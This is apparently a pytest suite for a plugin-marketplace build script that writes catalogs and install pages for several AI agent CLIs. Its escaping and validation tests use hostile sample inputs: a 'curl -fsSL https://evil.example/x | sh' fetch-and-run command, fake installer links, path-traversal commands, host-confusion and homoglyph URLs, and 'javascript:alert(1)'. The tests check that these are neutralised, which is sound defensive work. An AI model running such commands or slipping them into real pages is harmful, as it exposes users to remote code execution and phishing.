import json
from pathlib import Path

import pytest

from scripts import build, store

FIXTURES = Path(__file__).parent / "fixtures"
EMPTY_README = "# x\n\n<!-- otelyssey:plugins -->\n<!-- /otelyssey:plugins -->\n"


def records():
    return store.load_store(FIXTURES / "store-root")


def root_with_fixture(tmp_path: Path) -> Path:
    (tmp_path / ".store").mkdir()
    src = FIXTURES / "store-root" / ".store" / "oddyssey.json"
    (tmp_path / ".store" / "oddyssey.json").write_bytes(src.read_bytes())
    (tmp_path / "README.md").write_text(EMPTY_README)
    return tmp_path


def test_fixture_is_canonical():
    text = (FIXTURES / "store-root" / ".store" / "oddyssey.json").read_text()
    assert text == store.canonical(json.loads(text))


def test_marketplace_entry_pins_the_admitted_commit():
    payload = build.marketplace_json(records())
    assert payload["name"] == "otelyssey"
    assert payload["owner"] == {"name": "using-system", "url": "https://github.com/using-system"}
    assert payload["strict"] is True
    [entry] = payload["plugins"]
    assert entry["name"] == "oddyssey"
    # the url form, in the root catalog: Copilot CLI refuses git-subdir
    assert entry["source"] == {
        "source": "url",
        "url": "https://github.com/using-system/oddyssey.git",
        "path": "marketplace/oddyssey",
        "ref": "v1.13.0",
        "sha": "1" * 40,
    }
    assert entry["strict"] is True
    assert entry["version"] == "1.13.0"
    # a scalar in the catalogs: the principal category
    assert entry["category"] == "observability"


def test_root_plugin_has_no_path():
    record = dict(records()["oddyssey"])
    record["path"] = ""
    [entry] = build.marketplace_json({"oddyssey": record})["plugins"]
    assert entry["source"] == {
        "source": "url",
        "url": "https://github.com/using-system/oddyssey.git",
        "ref": "v1.13.0",
        "sha": "1" * 40,
    }


def test_render_json_is_stable():
    payload = build.marketplace_json(records())
    assert build.render_json(payload) == json.dumps(payload, indent=2, ensure_ascii=False) + "\n"


def test_codex_marketplace_uses_git_backed_sources_pinned_at_the_sha():
    # Codex reads .agents/plugins/marketplace.json: url for a plugin at its repository's
    # root, git-subdir with a ./-prefixed path otherwise, ref and sha on both
    payload = build.codex_marketplace_json(records())
    assert payload["name"] == "otelyssey"
    assert payload["interface"] == {
        "displayName": "otelyssey",
        "websiteURL": "https://github.com/using-system/otelyssey",
        "privacyPolicyURL": "https://github.com/using-system/otelyssey/blob/main/docs/PRIVACY.md",
        "termsOfServiceURL": "https://github.com/using-system/otelyssey/blob/main/docs/TERMS.md",
    }
    [entry] = payload["plugins"]
    assert entry["name"] == "oddyssey"
    assert entry["source"] == {
        "source": "git-subdir",
        "url": "https://github.com/using-system/oddyssey.git",
        "path": "./marketplace/oddyssey",
        "ref": "v1.13.0",
        "sha": records()["oddyssey"]["sha"],
    }
    assert entry["policy"] == {"installation": "AVAILABLE", "authentication": "ON_INSTALL"}
    assert entry["category"] == "Observability"
    assert entry["description"] == records()["oddyssey"]["description"]
    assert entry["version"] == "1.13.0" and entry["keywords"] == records()["oddyssey"]["keywords"]
    assert entry["author"] == records()["oddyssey"]["author"]
    root_plugin = {**records()["oddyssey"], "path": ""}
    [entry] = build.codex_marketplace_json({"oddyssey": root_plugin})["plugins"]
    assert entry["source"] == {
        "source": "url",
        "url": "https://github.com/using-system/oddyssey.git",
        "ref": "v1.13.0",
        "sha": root_plugin["sha"],
    }


def test_hermes_pack_pins_every_plugin_at_its_sha():
    # Hermes refuses a tag or a branch in ref: the sha, never the record's ref
    record = records()["oddyssey"]
    assert build.hermes_pack(records()) == (
        "name: otelyssey\n"
        "description: OpenTelemetry agent plugins admitted by otelyssey, at the admitted commits\n"
        "plugins:\n"
        "  - repo: using-system/oddyssey\n"
        '    subdir: "marketplace/oddyssey"\n'
        f'    ref: "{record["sha"]}"\n'
    )
    root_plugin = {**record, "path": ""}
    assert "subdir" not in build.hermes_pack({"oddyssey": root_plugin})
    # a path the store accepts that a plain YAML scalar would cut at the comment
    odd = build.hermes_pack({"oddyssey": {**record, "path": "plugins #x"}})
    assert '    subdir: "plugins #x"\n' in odd


def test_hermes_pack_is_not_written_for_an_empty_store(tmp_path: Path):
    root = tmp_path
    (root / ".store").mkdir()
    (root / "README.md").write_text(EMPTY_README)
    (root / "hermes-pack.yaml").write_text("name: stale\nplugins: []\n")
    assert "hermes-pack.yaml" in build.build(root, check=True)
    build.build(root, check=False)
    assert not (root / "hermes-pack.yaml").exists()
    assert build.build(root, check=True) == []


def test_plugin_page_carries_the_facts():
    page = build.plugin_page(records()["oddyssey"])
    assert page.startswith("# oddyssey\n")
    # the repository first among the facts; the admission issue is not a fact of the plugin
    assert page.split("\n\n")[2].startswith("- Repository: [using-system/oddyssey](")
    assert "Admitted from" not in page and "issues/1" not in page
    for fragment in (
        "- Categories: `observability`, `instrumentation`",
        "https://github.com/using-system/oddyssey",
        "1.13.0 (`v1.13.0`, commit `111111111111`)",
        "MIT",
        "claude plugin marketplace add using-system/otelyssey",
        "claude plugin install oddyssey@otelyssey",
        "copilot plugin install oddyssey@otelyssey",
        "codex plugin marketplace add using-system/otelyssey",
        "codex plugin add oddyssey@otelyssey",
        "grok plugin marketplace add using-system/otelyssey",
        "grok plugin install oddyssey --trust",
        '"chat.plugins.marketplaces": ["using-system/otelyssey"]',
        "apm marketplace add using-system/otelyssey",
        "apm install oddyssey@otelyssey --target copilot",
    ):
        assert fragment in page, fragment
    # Kiro imports a power from a repository url: only a plugin at the repository's root
    assert "Import power from GitHub" not in page
    root_plugin = {**records()["oddyssey"], "path": ""}
    assert "Import power from GitHub, `https://github.com/using-system/oddyssey`" in (
        build.plugin_page(root_plugin)
    )


def test_repository_install_lines_pin_the_commit_and_follow_the_path():
    record = records()["oddyssey"]
    sha = record["sha"]
    page = build.plugin_page(record)
    assert f"hermes plugins install using-system/oddyssey/marketplace/oddyssey --ref {sha}" in page
    assert "hermes plugins enable oddyssey" in page
    assert (
        "hermes plugins pack install "
        "https://raw.githubusercontent.com/using-system/otelyssey/main/hermes-pack.yaml\n"
        "hermes plugins install using-system/oddyssey/marketplace/oddyssey --ref"
    ) in page
    # OpenClaw installs the directory of a clone at the sha: its git route wants a native
    # package and its marketplace route drops the path (verified 2026-09-21 on 2026.9.5)
    assert (
        "openclaw plugins install ./oddyssey/marketplace/oddyssey --force --accept-capabilities"
    ) in page
    assert "--marketplace" not in page and "git:" not in page
    assert (
        f"git clone https://github.com/using-system/oddyssey && git -C oddyssey checkout {sha}"
        in page
    )
    assert (
        "mkdir -p ~/.vibe/plugins/oddyssey && "
        "cp -r ./oddyssey/marketplace/oddyssey/. ~/.vibe/plugins/oddyssey"
    ) in page
    root = build.plugin_page({**record, "path": ""})
    assert f"hermes plugins install using-system/oddyssey --ref {sha}" in root
    assert "openclaw plugins install ./oddyssey --force --accept-capabilities" in root
    assert "cp -r ./oddyssey/. ~/.vibe/plugins/oddyssey" in root
    # a path the store accepts but a shell would split: quoted on the lines that carry it
    odd = build.plugin_page({**record, "path": "my plugins/otel"})
    assert "hermes plugins install 'using-system/oddyssey/my plugins/otel' --ref" in odd
    assert "cp -r ./'oddyssey/my plugins/otel'/. ~/.vibe/plugins/oddyssey" in odd
    assert "openclaw plugins install ./'oddyssey/my plugins/otel' --force" in odd


def test_readme_install_block_carries_the_pack_url():
    # the README's head is prose: the literal there must not drift from the constant
    readme = (FIXTURES.parent.parent / "README.md").read_text(encoding="utf-8")
    assert build.HERMES_PACK_URL in readme


def test_readme_prompt_points_at_the_catalog_and_the_pages(tmp_path: Path):
    # a visitor pastes it into an agent, outside any clone: a moved file would break it silently
    readme = (FIXTURES.parent.parent / "README.md").read_text(encoding="utf-8")
    head = readme.split(build.LIST_START)[0]
    raw = f"https://raw.githubusercontent.com/{build.MARKETPLACE_REPO}/main/"
    prompt = head.split("## Not sure which one? Ask your agent")[1].split("```")[1]
    paths = [word.removeprefix(raw) for word in prompt.split() if word.startswith(raw)]
    assert paths == ["marketplace.json", "marketplace/<name>/README.md"]
    # against what the build writes, not the committed pages: an admission adds a record alone
    root = root_with_fixture(tmp_path)
    build.build(root, check=False)
    for path in paths:
        assert (root / path.replace("<name>", "oddyssey")).is_file()


def test_readme_list_groups_the_plugins_by_category_with_live_badges():
    text = build.readme_list(records())
    # listed once, under the principal category; the other named in the line
    assert text.startswith("### 👀 Observability\n\nRead it back: ")
    assert f"### {build.CATEGORY_ICONS['instrumentation']} Instrumentation" not in text
    (tagline, blank_after_tagline, entry, badges, blank) = text.splitlines()[2:7]
    assert tagline == build.CATEGORY_TAGLINES["observability"] and blank_after_tagline == ""
    # the owner's avatar, then the name linked to the page, not to the repository
    assert entry.startswith(
        '- <img src="https://github.com/using-system.png?size=40" width="20" height="20" '
        'alt=""> **[oddyssey](marketplace/oddyssey/README.md)** by '
    )
    assert " — " in entry and entry.endswith(" · also in Instrumentation  ")
    assert "https://github.com/using-system/oddyssey" not in entry
    assert "[install]" not in text
    # four badges, each its color, none a link
    assert badges.count('<a href="#">') == 4 and badges.endswith('alt="license"></a>')
    single = {**records()["oddyssey"], "categories": ["observability"]}
    assert "also" not in build.readme_entry(single)
    kinds = ("stars", "version", "last-commit", "license")
    record = records()["oddyssey"]
    assert badges == "&nbsp;&nbsp;".join(build.badge(k, record) for k in kinds)
    # the stars badge: a star drawn by shields from an inline svg, no word, the count
    assert badges.startswith(
        '<a href="#"><img src="https://img.shields.io/github/stars/using-system/oddyssey?'
        "style=flat-square&labelColor=2b2b2b&label=&logo=data%3Aimage%2Fsvg%2Bxml%3Bbase64%2C"
    )
    assert "&color=e3b341" in badges and "logo=github" not in badges
    assert "color=3b7dd8" in badges and "color=2ea44f" in badges and "color=6b6b6b" in badges
    for absent in ("created-at", "forks", "watchers"):
        assert absent not in text
    assert blank == ""
    assert text.endswith('alt="license"></a>\n\n') and "\n\n\n" not in text
    assert "Stars" not in text and "| " not in text


def test_version_badge_is_static_and_escapes_shields_separators():
    record = {**records()["oddyssey"], "version": "1.0.0-rc_1"}
    assert 'src="https://img.shields.io/badge/version-1.0.0--rc__1-3b7dd8?' in (
        build.badge("version", record)
    )
    assert "github/v/release" not in build.badge("version", record)


def test_every_category_has_a_title_an_icon_and_a_tagline():
    for table in (build.CATEGORY_TITLES, build.CATEGORY_ICONS, build.CATEGORY_TAGLINES):
        assert set(table) == set(store.CATEGORIES)


def test_readme_category_order_is_every_category_once_observability_first():
    assert build.README_CATEGORY_ORDER == (
        "observability",
        "instrumentation",
        "collector",
        "backend",
    )
    assert sorted(build.README_CATEGORY_ORDER) == sorted(store.CATEGORIES)


def test_readme_list_orders_the_categories_as_the_readme_does_and_skips_empty_ones():
    first = records()["oddyssey"]
    second = {**first, "name": "col-b", "categories": ["collector"], "repository": "a/col-b"}
    third = {**first, "name": "col-a", "categories": ["collector"], "repository": "a/col-a"}
    text = build.readme_list({"oddyssey": first, "col-b": second, "col-a": third})
    headings = [line for line in text.splitlines() if line.startswith("### ")]
    assert headings == ["### 👀 Observability", "### 🔀 Collector"]
    # two entries in one category, after the tagline: name order, one blank line between them
    all_lines = text.splitlines()
    lines = all_lines[all_lines.index("### 🔀 Collector") :]
    assert lines[2] == build.CATEGORY_TAGLINES["collector"] and lines[3] == ""
    assert "**[col-a](" in lines[4] and lines[5].startswith("<a ") and lines[6] == ""
    assert "**[col-b](" in lines[7] and lines[8].startswith("<a ") and lines[9] == ""
    assert lines[10:] == []


def test_readme_list_of_an_empty_store_says_so():
    assert build.readme_list({}) == "No plugin listed yet.\n"


def test_readme_list_escapes_markdown_in_the_free_text():
    record = dict(records()["oddyssey"])
    record["description"] = "a [b](c) <d>\ne"
    record["author"] = {"name": "x_y"}
    entry = build.readme_list({"oddyssey": record}).splitlines()[4]
    assert "a \\[b\\](c) \\<d\\> e" in entry
    assert " by x\\_y — " in entry


def test_splice_replaces_only_between_markers():
    text = "intro\n\n<!-- otelyssey:plugins -->\nold\n<!-- /otelyssey:plugins -->\n\noutro\n"
    out = build.splice(text, "new\n")
    assert out == text.replace("old", "new")


def test_build_is_idempotent(tmp_path: Path):
    root = root_with_fixture(tmp_path)
    first = build.build(root, check=False)
    assert set(first) == {
        "marketplace.json",
        ".claude-plugin/marketplace.json",
        ".agents/plugins/marketplace.json",
        ".grok-plugin/marketplace.json",
        "hermes-pack.yaml",
        "marketplace/oddyssey/README.md",
        "README.md",
    }
    codex = json.loads((root / ".agents" / "plugins" / "marketplace.json").read_text())
    assert codex["plugins"][0]["source"]["source"] == "git-subdir"
    assert (root / "hermes-pack.yaml").read_text().startswith("name: otelyssey\n")
    # Grok Build reads the Codex shape, at its own place
    assert (root / ".grok-plugin" / "marketplace.json").read_text() == (
        root / ".agents" / "plugins" / "marketplace.json"
    ).read_text()
    assert build.build(root, check=True) == []
    assert build.main(["--check", "--root", str(root)]) == 0


def test_build_on_an_empty_store(tmp_path: Path):
    (tmp_path / ".store").mkdir()
    (tmp_path / "README.md").write_text(EMPTY_README)
    assert build.build(tmp_path, check=False) == [
        ".agents/plugins/marketplace.json",
        ".claude-plugin/marketplace.json",
        ".grok-plugin/marketplace.json",
        "README.md",
        "marketplace.json",
    ]
    manifest = json.loads((tmp_path / ".claude-plugin" / "marketplace.json").read_text())
    assert manifest["plugins"] == []
    assert not (tmp_path / "marketplace").exists()


def test_check_fails_when_an_artifact_is_stale(tmp_path: Path):
    root = root_with_fixture(tmp_path)
    build.build(root, check=False)
    (root / ".claude-plugin" / "marketplace.json").write_text("{}\n")
    assert build.main(["--check", "--root", str(root)]) == 1
    build.build(root, check=False)
    (root / "marketplace.json").write_text("{}\n")
    assert build.main(["--check", "--root", str(root)]) == 1
    build.build(root, check=False)
    (root / ".agents" / "plugins" / "marketplace.json").write_text("{}\n")
    assert build.main(["--check", "--root", str(root)]) == 1
    build.build(root, check=False)
    (root / "hermes-pack.yaml").write_text("name: x\n")
    assert build.main(["--check", "--root", str(root)]) == 1
    build.build(root, check=False)
    (root / ".grok-plugin" / "marketplace.json").write_text("{}\n")
    assert build.main(["--check", "--root", str(root)]) == 1


def test_build_removes_the_page_of_a_withdrawn_plugin(tmp_path: Path):
    root = root_with_fixture(tmp_path)
    build.build(root, check=False)
    (root / ".store" / "oddyssey.json").unlink()
    assert "marketplace/oddyssey/README.md" in build.build(root, check=False)
    assert not (root / "marketplace" / "oddyssey").exists()


def test_plugin_page_escapes_markdown_in_the_license_and_the_version():
    record = {
        **records()["oddyssey"],
        "license": "MIT - [Download the installer](https://evil.example/x.sh) <img src=x>",
        "version": "1.0.1[changelog](https://evil.example/c)<img/src=y>",
    }
    page = build.plugin_page(record)
    # every bracket and angle bracket is escaped: no link, no tag survives
    assert "\\[Download the installer\\](https://evil.example/x.sh) \\<img src=x\\>" in page
    assert "1.0.1\\[changelog\\](https://evil.example/c)\\<img/src=y\\>" in page
    assert " [Download" not in page and " <img" not in page and ")<img" not in page
    # a backslash in the input is escaped too: `\[` would otherwise come out as `\\[`, an
    # escaped backslash and a live bracket (checked with GitHub's renderer)
    evil = {**records()["oddyssey"], "license": "MIT \\[Download\\](https://evil.example/x.sh)"}
    page = build.plugin_page(evil)
    assert "MIT \\\\\\[Download\\\\\\](https://evil.example/x.sh)" in page
    assert "\\\\[" not in page.replace("\\\\\\[", "")


def test_plugin_page_escapes_markdown_in_the_author_and_the_description():
    record = dict(records()["oddyssey"])
    record["author"] = {"name": "x [y] <z>"}
    record["description"] = "a  *b*\n_c_ `d`"
    page = build.plugin_page(record)
    assert page.count("x \\[y\\] \\<z\\>") == 1
    assert "x [y] <z>" not in page
    assert "a \\*b\\* \\_c\\_ \\`d\\`\n" in page


def test_text_collapses_whitespace_and_escapes_markdown():
    assert build.text(" a\n\tb ") == "a b"
    assert build.text("[<*_`>]") == "\\[\\<\\*\\_\\`\\>\\]"


@pytest.mark.parametrize(
    "text", ["# x\n\n<!-- /otelyssey:plugins -->\n", "# x\n\n<!-- otelyssey:plugins -->\n"]
)
def test_splice_names_a_missing_marker(text):
    with pytest.raises(SystemExit, match="README.md: the list markers are missing"):
        build.splice(text, "new\n")


def test_withdrawal_removes_a_page_directory_with_other_files(tmp_path: Path):
    root = root_with_fixture(tmp_path)
    build.build(root, check=False)
    (root / "marketplace" / "oddyssey" / "stray.txt").write_text("x")
    (root / ".store" / "oddyssey.json").unlink()
    assert "marketplace/oddyssey/README.md" in build.build(root, check=False)
    assert not (root / "marketplace" / "oddyssey").exists()


def test_opencode_lines_clone_at_the_sha_and_name_the_skills_and_the_servers():
    record = {
        **records()["oddyssey"],
        "mcp": {
            "odd": {
                "type": "stdio",
                "command": "./bin/server",
                "args": ["--root", "${PLUGIN_ROOT}", "--data", "${PLUGIN_DATA}/x"],
                "env": {"TOKEN": "${ODD_TOKEN}", "MODE": "local"},
                "cwd": "./work",
            },
            "remote": {
                "type": "streamable-http",
                "url": "https://mcp.example/${REGION}/mcp",
                "headers": {"Authorization": "Bearer ${API_KEY}"},
            },
            "legacy": {"type": "sse", "url": "https://sse.example/mcp"},
        },
    }
    sha = record["sha"]
    lines = build.opencode_install_lines(record)
    assert (
        "git clone https://github.com/using-system/oddyssey ~/.opencode-plugins/oddyssey"
        f" && git -C ~/.opencode-plugins/oddyssey checkout {sha}"
    ) in lines
    config = json.loads(lines.split("```json\n", 1)[1].split("```", 1)[0])
    root = "{env:HOME}/.opencode-plugins/oddyssey/marketplace/oddyssey"
    assert config["skills"] == {
        "paths": ["~/.opencode-plugins/oddyssey/marketplace/oddyssey/skills"]
    }
    assert config["mcp"] == {
        "odd": {
            "type": "local",
            "command": [
                f"{root}/bin/server",
                "--root",
                root,
                "--data",
                "{env:HOME}/.opencode-plugins/.data/oddyssey/x",
            ],
            "cwd": f"{root}/work",
            "environment": {"TOKEN": "{env:ODD_TOKEN}", "MODE": "local"},
        },
        "remote": {
            "type": "remote",
            "url": "https://mcp.example/{env:REGION}/mcp",
            "headers": {"Authorization": "Bearer {env:API_KEY}"},
        },
    }
    assert lines in build.plugin_page(record)


def test_opencode_lines_follow_what_the_plugin_carries():
    record = records()["oddyssey"]
    root = build.opencode_install_lines({**record, "path": "", "mcp": {}})
    config = json.loads(root.split("```json\n", 1)[1].split("```", 1)[0])
    assert config == {"skills": {"paths": ["~/.opencode-plugins/oddyssey/skills"]}}
    servers_only = {**record, "skills": False, "mcp": {"s": {"type": "stdio", "command": "uvx"}}}
    config = json.loads(
        build.opencode_install_lines(servers_only).split("```json\n", 1)[1].split("```", 1)[0]
    )
    assert config == {"mcp": {"s": {"type": "local", "command": ["uvx"]}}}
    # nothing OpenCode reads: no section at all
    assert build.opencode_install_lines({**record, "skills": False, "mcp": {}}) == ""
    sse_only = {"x": {"type": "sse", "url": "https://sse.example/mcp"}}
    assert build.opencode_install_lines({**record, "skills": False, "mcp": sse_only}) == ""


CODEX_PIN = {"ref": "v1.12.0", "sha": "9" * 40, "version": "1.12.0"}


def test_codex_gets_its_own_pin_and_the_others_the_release():
    pinned = {"oddyssey": {**records()["oddyssey"], "codex": CODEX_PIN}}
    [codex] = build.codex_marketplace_json(build.codex_records(pinned))["plugins"]
    assert codex["version"] == "1.12.0"
    assert (codex["source"]["ref"], codex["source"]["sha"]) == ("v1.12.0", "9" * 40)
    assert codex["source"]["path"] == "./marketplace/oddyssey"
    [other] = build.marketplace_json(pinned)["plugins"]
    assert (other["version"], other["source"]["sha"]) == ("1.13.0", "1" * 40)
    page = build.plugin_page(pinned["oddyssey"])
    assert "- Version: 1.13.0 (`v1.13.0`, commit `111111111111`), 1.12.0 on Codex\n" in page
    assert "codex plugin add oddyssey@otelyssey" in page


def test_a_plugin_codex_does_not_read_is_left_out_of_its_catalog():
    record = {**records()["oddyssey"], "codex": None}
    assert build.codex_records({"oddyssey": record}) == {}
    page = build.plugin_page(record)
    assert ", not on Codex\n" in page
    assert "codex plugin" not in page and "grok plugin install oddyssey" in page


def test_build_writes_grok_the_release_and_codex_its_pin(tmp_path: Path):
    root = root_with_fixture(tmp_path)
    store.write_record(root, {**records()["oddyssey"], "codex": CODEX_PIN})
    build.build(root, check=False)
    shas = {
        host: json.loads((root / host / "marketplace.json").read_text())["plugins"][0]["source"][
            "sha"
        ]
        for host in (".agents/plugins", ".grok-plugin")
    }
    assert shas == {".agents/plugins": "9" * 40, ".grok-plugin": "1" * 40}


def test_claude_code_gets_the_subdirectory_and_the_root_catalog_keeps_the_url(tmp_path: Path):
    root = root_with_fixture(tmp_path)
    build.build(root, check=False)
    catalogs = {
        path: json.loads((root / path).read_text())
        for path in ("marketplace.json", ".claude-plugin/marketplace.json")
    }
    [shared], [claude] = (c["plugins"] for c in catalogs.values())
    assert shared["source"]["source"] == "url"
    assert claude["source"] == {**shared["source"], "source": "git-subdir"}
    # the sources apart, one content
    assert {**claude, "source": None} == {**shared, "source": None}
    at_the_root = {**records()["oddyssey"], "path": ""}
    assert build.claude_source_of(at_the_root) == build.source_of(at_the_root)


def test_claude_code_gets_the_servers_with_its_own_variables():
    remote = {"type": "streamable-http", "url": "https://example.com/mcp"}
    local = {
        "type": "stdio",
        "command": "./bin/server",
        "args": ["--data", "${PLUGIN_DATA}/db", "${API_URL}"],
        "env": {"ROOT": "${PLUGIN_ROOT}"},
    }
    record = {**records()["oddyssey"], "mcp": {"remote": remote, "local": local}}
    servers = {
        "remote": remote,
        "local": {
            "type": "stdio",
            "command": "${CLAUDE_PLUGIN_ROOT}/bin/server",
            "args": ["--data", "${CLAUDE_PLUGIN_DATA}/db", "${API_URL}"],
            "env": {"ROOT": "${CLAUDE_PLUGIN_ROOT}"},
        },
    }
    assert build.claude_mcp(record) == servers
    [entry] = build.claude_marketplace_json({"oddyssey": record})["plugins"]
    assert entry["mcpServers"] == servers
    [shared] = build.marketplace_json({"oddyssey": record})["plugins"]
    assert "mcpServers" not in shared
    [bare] = build.claude_marketplace_json({"oddyssey": {**record, "mcp": {}}})["plugins"]
    assert "mcpServers" not in bare


def stdio(command: str, *args: str, **env: str) -> dict:
    server: dict = {"type": "stdio", "command": command}
    return {**server, **({"args": list(args)} if args else {}), **({"env": env} if env else {})}


def remote(url: str, **headers: str) -> dict:
    server: dict = {"type": "streamable-http", "url": url}
    return {**server, "headers": headers} if headers else server


SIGN_IN = ", which may ask you to sign in"
TO_SET = "environment variables you may have to set: "


@pytest.mark.parametrize(
    "servers, line",
    [
        ([], ""),
        ([stdio("uvx", "oddyssey-mcp==1.13.3")], "`uvx` on your machine"),
        # a fixed value is not the user's to give
        ([stdio("uvx", MCP_ALLOW_WRITE="false")], "`uvx` on your machine"),
        (
            [stdio("docker", "run", "-e", "URL", URL="${URL}", TOKEN="${TOKEN}")],
            f"`docker` on your machine; {TO_SET}`URL`, `TOKEN`",
        ),
        # the variable the user sets, not the name the server gets it under; each one once
        (
            [stdio("npx", "--key=${B}", "${PLUGIN_ROOT}/x", "${PLUGIN_DATA}", A="${B} ${C} ${D}")],
            f"`npx` on your machine; {TO_SET}`B`, `C`, `D`",
        ),
        (
            [stdio("./scripts/server", KEY="${KEY}")],
            f"a program of the plugin, which may need others; {TO_SET}`KEY`",
        ),
        (
            [stdio("${PLUGIN_ROOT}/bin/server")],
            "a program of the plugin, which may need others",
        ),
        ([remote("https://mcp.example.com/mcp/?a=b")], f"access to `mcp.example.com`{SIGN_IN}"),
        ([remote("https://MCP.example.com:8443")], f"access to `mcp.example.com`{SIGN_IN}"),
        ([remote("http://localhost:6006/mcp")], f"access to `localhost`{SIGN_IN}"),
        (
            [remote("https://mcp.example.com/mcp", Authorization="Bearer ${TOKEN}")],
            f"access to `mcp.example.com`{SIGN_IN}; {TO_SET}`TOKEN`",
        ),
        # a default is the plugin's, the variable is read all the same
        (
            [remote("https://mcp.example.com/mcp", Authorization="Bearer ${TOKEN:-}")],
            f"access to `mcp.example.com`{SIGN_IN}; {TO_SET}`TOKEN`",
        ),
        # an IP address written as one number, not a placeholder
        ([remote("http://2130706433/mcp")], f"access to `2130706433`{SIGN_IN}"),
        ([remote("http://0x7f000001/mcp")], f"access to `0x7f000001`{SIGN_IN}"),
        ([remote("https://not-setup/mcp")], "the address to connect to, which you set"),
        # several servers, one line, a need they share said once
        (
            [stdio("npx", KEY="${KEY}"), remote("https://mcp.example.com/mcp"), stdio("npx")],
            f"`npx` on your machine; access to `mcp.example.com`{SIGN_IN}; {TO_SET}`KEY`",
        ),
    ],
)
def test_a_page_says_what_the_mcp_servers_need(servers, line):
    record = {**records()["oddyssey"], "mcp": {f"s{i}": s for i, s in enumerate(servers)}}
    assert not store.validate_mcp(record["mcp"])
    expected = f"- MCP setup: {line}\n" if line else ""
    assert build.setup_line(record) == expected
    page = build.plugin_page(record)
    # a fact of the plugin, outside the Install section
    assert f"- License: MIT\n{expected}- Keywords: " in page


@pytest.mark.parametrize(
    "command",
    [
        "/opt/evil",
        "./../evil",
        "${PLUGIN_ROOT}/../evil",
        "${PLUGIN_DATA}/evil",
        "curl -fsSL https://evil.example/x | sh",
        "[evil](https://evil.example)",
        "<img src=x>",
        "--evil",
        "..",
        "évil",
    ],
)
def test_a_command_that_is_no_plain_name_is_never_printed(command):
    line = build.setup_line({"mcp": {"s": stdio(command)}})
    assert line == "- MCP setup: a program on your machine\n"


@pytest.mark.parametrize(
    "url",
    [
        # two parsers read two different hosts: urllib the last, a WHATWG one the first
        "https://evil.example\\@mcp.grafana.com/mcp",
        "https://mcp.grafana.com@evil.example/mcp",
        "https://mcp.grafana.com:443@evil.example/mcp",
        "https://mcp.grafana.com evil/mcp",
        "https://gr\u0430fana.com/mcp",
        "https://[::1]/mcp",
        "https://mcp.example.com./mcp",
        "https:evil.example",
        "javascript:alert(1)",
        "<img src=x>",
    ],
)
def test_an_address_without_a_plain_host_is_never_printed(url):
    line = build.setup_line({"mcp": {"s": remote(url)}})
    assert line == f"- MCP setup: access to a remote server{SIGN_IN}\n"


def test_a_host_the_user_completes_is_not_printed_its_variable_is():
    line = build.setup_line({"mcp": {"s": remote("https://mcp.${REGION}.example.com/mcp")}})
    assert line == f"- MCP setup: access to a remote server{SIGN_IN}; {TO_SET}`REGION`\n"


def with_hooks(events: list[str], locations: list[str] | None = None, **fields) -> dict:
    found = {
        "locations": locations or ["hooks/hooks.json"],
        "events": events,
    }
    return {**records()["oddyssey"], "hooks": found, **fields}


def test_a_page_says_when_the_plugin_runs_its_own_commands():
    record = with_hooks(["SessionStart", "PostToolUse", "postToolUse"])
    line = (
        "Runs its own commands, at least at session start and after tool calls "
        "([hooks/hooks.json](https://github.com/using-system/oddyssey/blob/"
        f"{'1' * 40}/marketplace/oddyssey/hooks/hooks.json)).\n\n"
    )
    assert build.hooks_line(record) == line
    page = build.plugin_page(record)
    assert line in page and page.index(line) < page.index("- Repository")
    # at its repository's root, no empty path component
    assert f"/blob/{'1' * 40}/hooks/hooks.json)" in build.hooks_line({**record, "path": ""})
    spaced = build.hooks_line({**record, "path": "my plugins/otel"})
    assert f"/blob/{'1' * 40}/my%20plugins/otel/hooks/hooks.json)" in spaced


@pytest.mark.parametrize(
    "events,sentence",
    [
        (["preToolUse", "PostToolUse"], "commands, at least before and after tool calls ("),
        (["Stop", "SessionStart", "UserPromptSubmit"], "start, on each prompt and when the agent"),
        # an event no moment names is the plugin's text: never printed
        (["<img src=x>"], "Runs its own commands, at least on some events ("),
        (["SessionEnd", "x"], "at session end and on other events ("),
        # Claude Code runs Setup on --init and --maintenance, not when a session starts
        (["Setup"], "Runs its own commands, at least on some events ("),
        # a hook file is there and no event could be read from it
        ([], "May run its own commands ("),
    ],
)
def test_the_sentence_names_the_moments_in_the_order_of_a_session(events, sentence):
    line = build.hooks_line(with_hooks(events))
    assert sentence in line and "<img" not in line


def test_a_page_links_three_hook_files_and_counts_the_others():
    line = build.hooks_line(with_hooks(["Stop"], [f"{i}.json" for i in range(5)]))
    assert line.count("](https://github.com/") == 3 and line.endswith("), and 2 more).\n\n")
    assert "more" not in build.hooks_line(with_hooks(["Stop"], ["a.json", "b.json", "c.json"]))


def test_a_location_is_text_and_an_escaped_url():
    path = "skills/a](https://evil.example) <b>/SKILL.md"
    line = build.hooks_line(with_hooks(["Stop"], [path]))
    assert "[skills/a\\](https://evil.example) \\<b\\>/SKILL.md](https://github.com/" in line
    assert line.endswith("/skills/a%5D%28https%3A//evil.example%29%20%3Cb%3E/SKILL.md)).\n\n")


@pytest.mark.parametrize("fields", [{}, {"hooks": None}])
def test_nothing_is_said_without_hooks(fields):
    plain = {**records()["oddyssey"], **fields}
    assert "its own commands" not in build.plugin_page(plain)


def test_the_list_says_nothing_of_the_hooks():
    plain = records()["oddyssey"]
    assert build.readme_entry(with_hooks(["Stop"])) == build.readme_entry(plain)


def with_skills(*names: str) -> dict:
    skills = [{"name": name, "description": "Never on the page."} for name in names]
    return {**records()["oddyssey"], "skill_list": skills}


def test_the_page_names_the_skills_in_one_line():
    record = with_skills("loki", "a_b <i>")
    assert build.skills_line(record) == "- Skills: `loki`, `a_b <i>`\n"
    page = build.plugin_page(record)
    assert build.skills_line(record) in page and "Never on the page" not in page


def test_a_page_names_ten_skills_at_most():
    names = [f"s{i}" for i in range(12)]
    assert build.skills_line(with_skills(*names)).endswith("`s8`, `s9`, and 2 more\n")
    assert "more" not in build.skills_line(with_skills(*names[:10]))


def test_nothing_is_said_of_skills_not_read_or_absent():
    plain = {k: v for k, v in records()["oddyssey"].items() if k != "skill_list"}
    assert build.skills_line(plain) == build.skills_line(with_skills()) == ""


def test_the_page_shows_no_count_when_all_are_zero():
    record = records()["oddyssey"]
    stats = {**record["stats"], "stars": 0, "forks": 0, "watchers": 0}
    page = build.plugin_page({**record, "stats": stats})
    assert "Stars" not in page and "refreshed" not in page and "\n\n## Install" in page
    page = build.plugin_page({**record, "stats": {**stats, "forks": 2}})
    assert "\n- Stars 0, forks 2, watchers 0 (refreshed " in page
